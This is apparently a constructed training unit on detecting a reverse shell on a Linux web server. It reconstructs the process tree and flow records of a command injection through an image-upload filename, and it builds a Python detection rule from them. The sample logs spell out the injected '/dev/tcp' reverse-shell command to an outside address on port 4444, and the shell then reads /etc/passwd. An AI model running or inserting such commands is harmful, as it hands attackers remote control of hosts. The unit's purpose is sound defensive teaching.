## Intrusion Shapes: Web Service to Reverse Shell

*SecEng 05 · Chapter 1: Host Evidence · Unit 16 of 75. All records below are constructed for teaching. This unit covers one Linux host and its network flow records.*

### Advance Organizer

You can already rebuild a process tree. This unit asks which **shape** in that tree should alarm you, and what each link in the shape proves.

| You already know | One-line refresher |
| --- | --- |
| Building a tree from shuffled events (ch01.it06) | Link each process to its parent using a stable key (PID plus start time), not PID alone. |
| uid, euid, auid (ch01.it03) | `uid` is the account running the process, `euid` is the account its permissions are checked against, and `auid` remembers who originally logged in. |
| Addresses, ports, connections (ch00.it03) | A connection joins a source IP and port to a destination IP and port, and one side opens it. |

Three terms you need first:

- A **web service** is a program that listens on a port and answers requests from other machines.
- A **shell** (`sh`, `bash`) is a program that reads lines of text and runs them as commands.
- An **outbound** connection is one that your host opened toward another machine.

> [!question] Entry Prediction  
> A server's firewall blocks every incoming connection except to the website on port 443. An attacker finds a flaw that makes the website run **one** command line. They want to keep typing commands and seeing the results.
>
> Which machine must open the new connection? Where must the command program's typed input come from, and where must its screen output go?

> [!check]- Answer & Why  
> The **server** must open the connection, outward to the attacker's machine. A connection coming in from the attacker would be blocked.
>
> The command program must read its input from that connection and write its output into it. Without that wiring, it would have no keyboard to read and no screen the attacker could see.

### Concrete-to-Abstract Model

#### Concrete: the records

A sensor on host `web-01` (10.0.4.21), built on eBPF kernel hooks, records `execve`, `connect`, and `dup2`. `dup2(old, new)` is a system call meaning "make number `new` point where number `old` points". Read these once without judging them. Start times and `fork` records are left out to save width.

```json
{"ts":"2026-12-11T00:00:09.000Z","ev":"execve","pid":812,"ppid":1,"uid":33,"auid":4294967295,"exe":"/usr/bin/node","argv":["node","/srv/app/server.js"]}
{"ts":"2026-12-18T02:11:04.102Z","ev":"execve","pid":4120,"ppid":812,"uid":33,"exe":"/usr/bin/dash","argv":["/bin/sh","-c","convert /srv/up/a.png; bash -c 'bash -i >& /dev/tcp/203.0.113.44/4444 0>&1'; # -resize 200x200 t.jpg"]}
{"ts":"2026-12-18T02:11:04.110Z","ev":"execve","pid":4121,"ppid":4120,"uid":33,"exe":"/usr/bin/convert","argv":["convert","/srv/up/a.png"]}
{"ts":"2026-12-18T02:11:04.388Z","ev":"execve","pid":4122,"ppid":4120,"uid":33,"exe":"/usr/bin/bash","argv":["bash","-c","bash -i >& /dev/tcp/203.0.113.44/4444 0>&1"]}
{"ts":"2026-12-18T02:11:04.391Z","ev":"connect","pid":4122,"fd":3,"src":"10.0.4.21","sport":51544,"dst":"203.0.113.44","dport":4444}
{"ts":"2026-12-18T02:11:04.392Z","ev":"dup2","pid":4122,"oldfd":3,"newfd":1}
{"ts":"2026-12-18T02:11:04.392Z","ev":"dup2","pid":4122,"oldfd":1,"newfd":2}
{"ts":"2026-12-18T02:11:04.393Z","ev":"dup2","pid":4122,"oldfd":1,"newfd":0}
{"ts":"2026-12-18T02:11:04.395Z","ev":"execve","pid":4122,"ppid":4120,"uid":33,"exe":"/usr/bin/bash","argv":["bash","-i"]}
{"ts":"2026-12-18T02:11:19.020Z","ev":"execve","pid":4131,"ppid":4122,"uid":33,"exe":"/usr/bin/id","argv":["id"]}
{"ts":"2026-12-18T02:11:31.554Z","ev":"execve","pid":4138,"ppid":4122,"uid":33,"exe":"/usr/bin/cat","argv":["cat","/etc/passwd"]}
```

A separate device at the network edge wrote one **flow record**, a summary of a connection without its contents:

```json
{"first_seen":"2026-12-18T02:11:04.4Z","last_seen":"2026-12-18T02:18:10.0Z","src":"10.0.4.21","sport":51544,"dst":"203.0.113.44","dport":4444,"bytes_from_host":48213,"bytes_to_host":612}
```

#### Concept 1: standard input and output streams

A Linux process normally starts with three numbered channels already open. Each number is called a **file descriptor** (`fd`).

| fd | Name | Carries |
| --- | --- | --- |
| 0 | standard input | what the program reads |
| 1 | standard output | normal results |
| 2 | standard error | error messages |

The program uses the numbers without needing to know what is on the other end. It might be a terminal, a file, or a network connection. A new child gets copies of its parent's channels, so it talks to the same places.

While the process is alive, you can list what each number points to:

```text
$ ls -l /proc/4122/fd        (output simplified)
0 -> socket:[88231]
1 -> socket:[88231]
2 -> socket:[88231]
```

All three point to one socket. The bracketed number identifies that particular socket.

#### Concept 2: reverse shell

A **reverse shell** is a shell whose streams are tied to a connection that the **victim host opened outward** to a listener the attacker controls. It is "reverse" because an administrator normally connects *in* to a server, while here the server calls *out*.

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 720 300" width="720" height="300" role="img" aria-label="Stream wiring (svg_diagram)">  
<title>Stream wiring (svg_diagram)</title>  
<rect x="0" y="0" width="720" height="300" fill="`#ffffff`" />  
<g font-family="sans-serif" font-size="13" fill="#111" text-anchor="middle">  
<text x="20" y="22" text-anchor="start" font-weight="bold">Stream wiring (svg_diagram): normal shell</text>  
<rect x="30" y="36" width="160" height="60" fill="#eef" stroke="#222" />  
<text x="110" y="71">your terminal</text>  
<rect x="340" y="36" width="160" height="60" fill="#efe" stroke="#222" />  
<text x="420" y="71">shell</text>  
<line x1="190" y1="54" x2="340" y2="54" stroke="#222" marker-end="url(#s1)" />  
<text x="265" y="49">0: commands in</text>  
<line x1="340" y1="80" x2="190" y2="80" stroke="#222" marker-end="url(#s1)" />  
<text x="265" y="96">1, 2: output out</text>  
<text x="20" y="140" text-anchor="start" font-weight="bold">Reverse shell: same three streams, new far end</text>  
<rect x="30" y="178" width="140" height="60" fill="#efe" stroke="#222" />  
<text x="100" y="213">shell</text>  
<rect x="320" y="178" width="140" height="60" fill="#fee" stroke="#222" />  
<text x="390" y="213">socket</text>  
<rect x="570" y="178" width="140" height="60" fill="#fed" stroke="#222" />  
<text x="640" y="205">attacker's</text>  
<text x="640" y="223">listener</text>  
<line x1="320" y1="196" x2="170" y2="196" stroke="#222" marker-end="url(#s1)" />  
<text x="245" y="191">0: commands in</text>  
<line x1="170" y1="222" x2="320" y2="222" stroke="#222" marker-end="url(#s1)" />  
<text x="245" y="238">1, 2: output out</text>  
<line x1="460" y1="208" x2="570" y2="208" stroke="#222" stroke-width="2" marker-end="url(#s1)" />  
<text x="515" y="200">dials out</text>  
<line x1="515" y1="155" x2="515" y2="183" stroke="#a00" stroke-dasharray="5 4" />  
<line x1="515" y1="225" x2="515" y2="265" stroke="#a00" stroke-dasharray="5 4" />  
<text x="515" y="282" fill="#a00">network edge</text>  
</g>  
</svg>

In the records, `/dev/tcp/...` is not a real file. It is a `bash` feature: redirecting to that name makes `bash` open a TCP connection itself.

#### Concept 3: anomalous parent-child lineage

**Lineage** is the chain from a process up through its parent, grandparent, and so on. It is **anomalous** when it differs from what that ancestor normally does. To judge this you need a **baseline**, a record of what the service usually starts and where it usually connects.

A shell below `node` may be completely normal. Node's `exec` function runs its command through `/bin/sh -c`, so an app that makes thumbnails this way starts a shell for every upload. A shell below `node` that then talks to an unfamiliar outside address is a different matter.

#### The shape and its invariant

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 720 325" width="720" height="325" role="img" aria-label="Process tree wired to an outbound socket (svg_diagram)">  
<title>Process tree wired to an outbound socket (svg_diagram)</title>  
<rect x="0" y="0" width="720" height="325" fill="`#ffffff`" />  
<g font-family="sans-serif" font-size="13" fill="#111" text-anchor="middle">  
<text x="20" y="22" text-anchor="start" font-weight="bold">Process tree wired to an outbound socket (svg_diagram)</text>  
<line x1="310" y1="80" x2="310" y2="110" stroke="#222" />  
<line x1="260" y1="150" x2="135" y2="190" stroke="#222" />  
<line x1="340" y1="150" x2="360" y2="190" stroke="#222" />  
<line x1="330" y1="230" x2="295" y2="270" stroke="#222" />  
<line x1="390" y1="230" x2="425" y2="270" stroke="#222" />  
<rect x="200" y="40" width="220" height="40" fill="#eef" stroke="#222" />  
<text x="310" y="65">node server.js · 812</text>  
<rect x="200" y="110" width="220" height="40" fill="#efe" stroke="#222" />  
<text x="310" y="135">sh -c · 4120</text>  
<rect x="60" y="190" width="150" height="40" fill="#eee" stroke="#222" />  
<text x="135" y="215">convert · 4121</text>  
<rect x="270" y="190" width="180" height="40" fill="#fee" stroke="#a00" stroke-width="2" />  
<text x="360" y="215">bash -i · 4122</text>  
<rect x="250" y="270" width="90" height="40" fill="#efe" stroke="#222" />  
<text x="295" y="295">id · 4131</text>  
<rect x="370" y="270" width="110" height="40" fill="#efe" stroke="#222" />  
<text x="425" y="295">cat · 4138</text>  
<rect x="540" y="190" width="170" height="40" fill="#fed" stroke="#222" />  
<text x="625" y="215">203.0.113.44:4444</text>  
<line x1="450" y1="210" x2="540" y2="210" stroke="#a00" stroke-width="3" marker-end="url(#s2)" />  
<text x="432" y="65" text-anchor="start" fill="#a00">L1: network-facing service</text>  
<text x="432" y="135" text-anchor="start" fill="#a00">L2: command runner appears</text>  
<text x="495" y="254" text-anchor="start" fill="#a00">L3: streams 0, 1, 2 = socket</text>  
<text x="625" y="180" fill="#a00">L4: host dialled out</text>  
</g>  
</svg>

| Link | What it shows | What it does **not** show alone |
| --- | --- | --- |
| L1: a service is an ancestor | A likely way in: outside input reaches this program | That the service was abused |
| L2: a command runner descends from it | The service can be made to run commands | Malice, since apps do this legitimately |
| L3: its streams are a network socket | Someone at the far end can feed it commands and read results | Which side opened the connection |
| L4: the host opened that connection to an unfamiliar place | The control channel and its remote end | Who the person behind that address is |

**Invariant:** remote interactive control needs a program that runs instructions, plus a path carrying instructions in and results out. A reverse shell makes that path from a connection the victim opens.

### Worked → Faded Practice + Misconception Repair

#### Worked example: from records to claim

**Step 1: Build the tree.** 812 → 4120 → {4121, 4122}, and 4122 → {4131, 4138}.  
*Why:* a single `bash` record looks ordinary. The ancestors give it meaning.

**Step 2: Climb to the service.** 4122 descends from `node`, running as uid 33 (the web account on this host). `auid` 4294967295 means "unset".  
*Why:* no person's login started this chain. It came from a background service, which points toward input the service received.

**Step 3: Explain the odd command string.** The app meant to run `convert <filename> -resize ...`. The "filename" contained `;`, which ends one command and starts another, and `#`, which makes the shell ignore the rest.  
*Why:* this is the root cause candidate: the app pasted user text into a shell command. **[Inference]** Confirm it against the web request log and the source code.

**Step 4: Check the streams.** `connect` created fd 3. Three `dup2` calls copied it onto 1, 2, and 0. Then `execve` started `bash -i` in the **same PID**, keeping those streams.  
*Why:* `execve` replaces the program but, by default, leaves these channels open. That is how the new shell starts already wired.

**Step 5: Join the flow record.** Match source IP, source port, destination IP, destination port, and time.  
*Why:* the flow record has no PID. These fields are the join key. The session lasted about seven minutes, and far more data left the host than entered. **[Inference]** That fits short commands going in and longer results coming out.

**Step 6: State the claim with its limits.** "At 02:11:04 UTC a command injected through the Node service on `web-01` opened a reverse shell to 203.0.113.44:4444. `id` and `cat /etc/passwd` ran in it. The records do not show what else was typed, because commands built into the shell start no new process."

#### Worked example, continued: turn the shape into a rule

This program reads the event stream and remembers facts about each process.

```python
import json

SERVICES = {"/usr/bin/node"}                    # network-facing programs on this host
SHELLS   = {"/usr/bin/bash", "/usr/bin/dash"}
procs = {}                                      # (pid, start) -> what we know

def new_state():
    return {"exe": None, "under_service": False, "outbound": set(), "alerted": False}

for line in events:                             # assumes oldest first
    e = json.loads(line)
    key = (e["pid"], e["start"])

    if e["ev"] == "fork":                       # child inherits from its parent
        parent = procs.get((e["ppid"], e["pstart"]), new_state())
        procs[key] = {**parent, "outbound": set(parent["outbound"]), "alerted": False}
        continue

    p = procs.setdefault(key, new_state())

    if e["ev"] == "connect":                    # this host dialled out
        p["outbound"].add(e["fd"])
    elif e["ev"] == "dup2":                     # newfd now points where oldfd points
        if e["oldfd"] in p["outbound"]:
            p["outbound"].add(e["newfd"])
        else:
            p["outbound"].discard(e["newfd"])
    elif e["ev"] == "execve":
        p["exe"] = e["exe"]
        if e["exe"] in SERVICES:
            p["under_service"] = True

    # alert: a shell, below a service, reading AND writing a dialled-out socket
    if (p["exe"] in SHELLS and p["under_service"]
            and {0, 1} <= p["outbound"] and not p["alerted"]):
        p["alerted"] = True
        alert(key, e)
```

The service flag is copied at `fork` time. If a parent later exits and the child is reparented, the rule still remembers where it came from.

This is a teaching version. It ignores closed channels and `dup3` (used in place of `dup2` on some processor types). A real pipeline must also sort late events, load processes that were already running when it started, and cope with lost records.

#### How noisy is each version?

Take one day with 2,000 honest thumbnail requests and 1 attack.

| Rule | Alerts | True | Precision |
| --- | --- | --- | --- |
| A: any shell below a service | 2,001 | 1 | $1/2001 \approx 0.05\%$ |
| B: the code above | 1 | 1 | $100\%$ on this sample |

Zero false alarms in 2,000 honest cases does not prove the false positive rate is zero. A standard rough 95% upper limit after zero hits in $n$ independent trials is $3/n$, here $3/2000 = 0.15\%$. That still allows about 3 false alarms a day, so precision on an attack day could be as low as $1/(1+3) = 25\%$. Real requests are not fully independent, so treat the limit as approximate.

Rule B is quieter, but it catches fewer variations. You will meet one in the exit check.

#### Faded practice

Another host runs a Python web service. Steps 1 and 2 are done for you.

```text
09:40:11.900  execve  pid 930   /usr/bin/python3.12  (web service, uid 33, started at boot)
09:40:11.950  execve  pid 5210  ppid 930   /usr/bin/dash  -c "ping -c1 x; python3 -c '...'"
09:40:12.010  execve  pid 5212  ppid 5210  /usr/bin/python3.12  -c '...'
09:40:12.090  connect pid 5212  fd 3  10.0.4.30:40022 -> 198.51.100.9:443
09:40:12.091  dup2    pid 5212  3->0,  3->1,  3->2
09:40:12.095  execve  pid 5212  ppid 5210  /usr/bin/dash  /bin/sh -i
09:40:20.300  execve  pid 5219  ppid 5212  /usr/bin/whoami

Flow F1: 06:00:03  10.0.4.30:40980 -> 198.51.100.9:443
Flow F2: 09:40:12  10.0.4.30:40022 -> 198.51.100.9:443
```

Step 1 (tree): 930 → 5210 → 5212 → 5219. Step 2 (service): 5212 descends from the web service.

> [!question] Complete steps 3 to 5  
> 3. What is PID 5212 by the end, and where do its streams point?  
> 4. Which flow belongs to this session, and why?  
> 5. Would a rule that watches for destination port 4444 catch it?

> [!check]- Answer & Why  
> 3. It is now `/bin/sh` (`dash`), with 0, 1, and 2 on the socket. The same PID ran Python first. Python connected and rewired the streams, then `execve` replaced the program while keeping them.  
> 4. **F2**. Source port 40022 and the time both match. F1 went to the same destination but from a different source port, hours earlier. It deserves investigation, but it is not this connection.  
> 5. No. This session uses 443. A port number is a label chosen by whoever listens, so 443 does not prove the traffic is normal web encryption.

#### Misconception repair: "No malware file, so nothing bad happened"

Look at every program in the first tree: `node`, `dash`, `convert`, `bash`, `id`, `cat`. All are ordinary installed tools. Their file hashes would match the genuine copies, and nothing in these records shows a new program being saved to disk. **The harm is in how legitimate tools were combined and connected.**

This is also why fixed blocklists wear out:

| What you match on | Effort for the attacker to change it |
| --- | --- |
| Destination IP or port | Low: use another machine or number |
| Exact command text | Low: spell the same thing differently |
| Hash of a custom attack file | Low: change the file slightly. Here there is no such file. |
| The behaviour: remote control of a command runner | Higher: it is the thing the attacker needs |

Detection engineers call this idea of ranking clues by attacker effort the **Pyramid of Pain** (David Bianco's model). Blocklists still help against reused infrastructure, but they are not durable detection.

Two related traps:

- **"Collect more logs and we will see it."** The flow record helped because it shared fields with the `connect` record and had a comparable timestamp. Logs you cannot join or compare with a baseline mostly add volume.
- **"Kill the machine first."** Powering off ends the processes, the connection, and the live `/proc` listing. Containment is urgent, but choose the step knowing what evidence it destroys.

### Exit Check (Production & Transfer)

> [!question] 1. Explain the cause  
> Without looking back, explain why a reverse shell can work through a firewall that blocks incoming connections. Then say what each of L1 to L4 contributes.

> [!check]- Answer & Why  
> The blocked direction is incoming, but the victim opens this connection outward, so the incoming block never applies to it. The attacker then sends commands back along the established connection.
>
> L1 shows a likely entry point. L2 shows that commands can run. L3 shows that the far end can control the input and see the output. L4 shows that the host opened the channel and where it went. No single link is enough, because each has innocent forms.

> [!question] 2. Transfer to a new case
>
> 
>
```text
PID 6001  /usr/bin/python3.12   ancestors: sh (6000) <- node (812)
  3 -> network socket, this host connected to 192.0.2.77:8443
  4 -> pipe:[7001]   (writes into it)
  5 -> pipe:[7002]   (reads from it)
PID 6002  /usr/bin/bash -i      parent: 6001
  0 -> pipe:[7001]
  1 -> pipe:[7002]
  2 -> pipe:[7002]
```
>
> A **pipe** is a one-way channel between processes. (a) Is this remote shell control? (b) Why does Rule B stay silent? (c) How would you extend it, and what new false alarm must you guard against?

> [!check]- Answer & Why  
> **(a)** The wiring strongly indicates it. **[Inference]** Python can act as a relay: network → pipe 7001 → `bash`, then `bash` → pipe 7002 → Python → network. L3 is satisfied indirectly. Records of data moving, or the Python code, would confirm the relaying.
>
> **(b)** Rule B requires the shell's own 0 and 1 to be the dialled-out socket. Here they are pipes.
>
> **(c)** Follow each pipe number to the process holding the other end, and check whether that process has an outbound connection. On its own this is noisy: an app holding a database connection while running `convert` through a shell would match. Also require a destination **outside the service's baseline**. Do not depend on `-i`, which an attacker can leave out.
>
> A trusted destination that the attacker manages to use would still slip past, so record that as a known gap.

### Retention Anchors

**Core primitives**

- fd 0 is input, fd 1 is output, and fd 2 is errors. Children inherit them.
- A reverse shell is a shell controlled through a connection the victim opened.
- Lineage is anomalous relative to a baseline, not because of a name alone.

**Causal edges**

- Outside input → service runs a command → command runner appears → streams wired outward → remote control.
- `dup2` sets the wiring, and `execve` normally preserves it.
- Flow records join to `connect` events on addresses, ports, and time.

**Boundary conditions**

- A shell below a web service can be legitimate.
- Relays through pipes hide L3 from a direct socket check.
- A renamed or copied shell escapes a path list. A Python or other interpreter session may use no shell at all.
- A stream shown as "socket" may be a local link between programs, so confirm it is a network connection. **[Unverified]** Node commonly connects to its children this way.
- A missing sensor hook or a lost event can hide a link. Absence of a record is not proof of absence.

Next: these processes will eventually exit. The following unit asks what can outlive them.
